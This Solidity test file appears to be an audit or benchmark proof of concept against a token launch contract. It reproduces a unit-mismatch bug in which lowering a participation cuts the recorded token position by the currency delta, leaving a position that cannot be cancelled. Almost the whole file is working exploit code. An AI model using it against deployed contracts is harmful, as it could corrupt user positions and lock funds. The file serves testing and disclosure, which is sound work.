// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Types.sol";
import "../../src/Launch.sol";

contract Exploit_39_L00_r1 is ExhibitHarness {
    address internal attacker = user1;
    bytes32 internal newParticipationId = "newParticipationId";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupHighPriceGroup();
        _participate();
        _updateDown();

        uint256 recorded = launch.getUserTokensByLaunchGroup(testLaunchGroupId, testUserId);
        assertEq(recorded, 998e18, "token position should be wrongly reduced by currency delta");
        assertTrue(recorded != 999e18, "unit mismatch not reproduced");

        _assertCancelReverts();
    }

    function _setupHighPriceGroup() private {
        _setupLaunchGroup();
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 2e18, isEnabled: true})
        );
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: attacker,
            tokenAmount: 1000e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(attacker);
        currency.approve(address(launch), 2000e18);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateDown() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: testLaunchParticipationId,
            newLaunchParticipationId: newParticipationId,
            userId: testUserId,
            userAddress: attacker,
            tokenAmount: 999e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(attacker);
        launch.updateParticipation(req, sig);
    }

    function _assertCancelReverts() private {
        CancelParticipationRequest memory req = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: newParticipationId,
            userId: testUserId,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(attacker);
        vm.expectRevert();
        launch.cancelParticipation(req, sig);
    }
}
